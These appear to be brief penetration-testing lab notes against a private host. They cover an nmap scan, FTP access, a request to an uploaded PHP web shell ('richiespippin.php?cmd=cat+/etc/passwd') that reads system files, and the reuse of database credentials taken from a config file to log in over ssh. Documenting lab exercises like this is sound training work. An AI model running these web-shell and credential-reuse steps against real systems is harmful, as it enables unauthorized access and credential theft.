## Active Recon

`sudo nmap -sV 10.0.5.25`

`ssh pippin@10.0.5.25`

## Remote Code Execution

`ftp -i 10.0.5.25`
`10.0.5.25/upload/richiespippin.php?cmd=cat+/etc/passwd`

* I was able to get into the FTP server and then run the GET command to pull LocalSetting.php. Once I had it I ran it in a text editor and found a login I could use for MariaDB. The password also worked for one of the accounts in the /etc/passwd file so I could ssh with that. 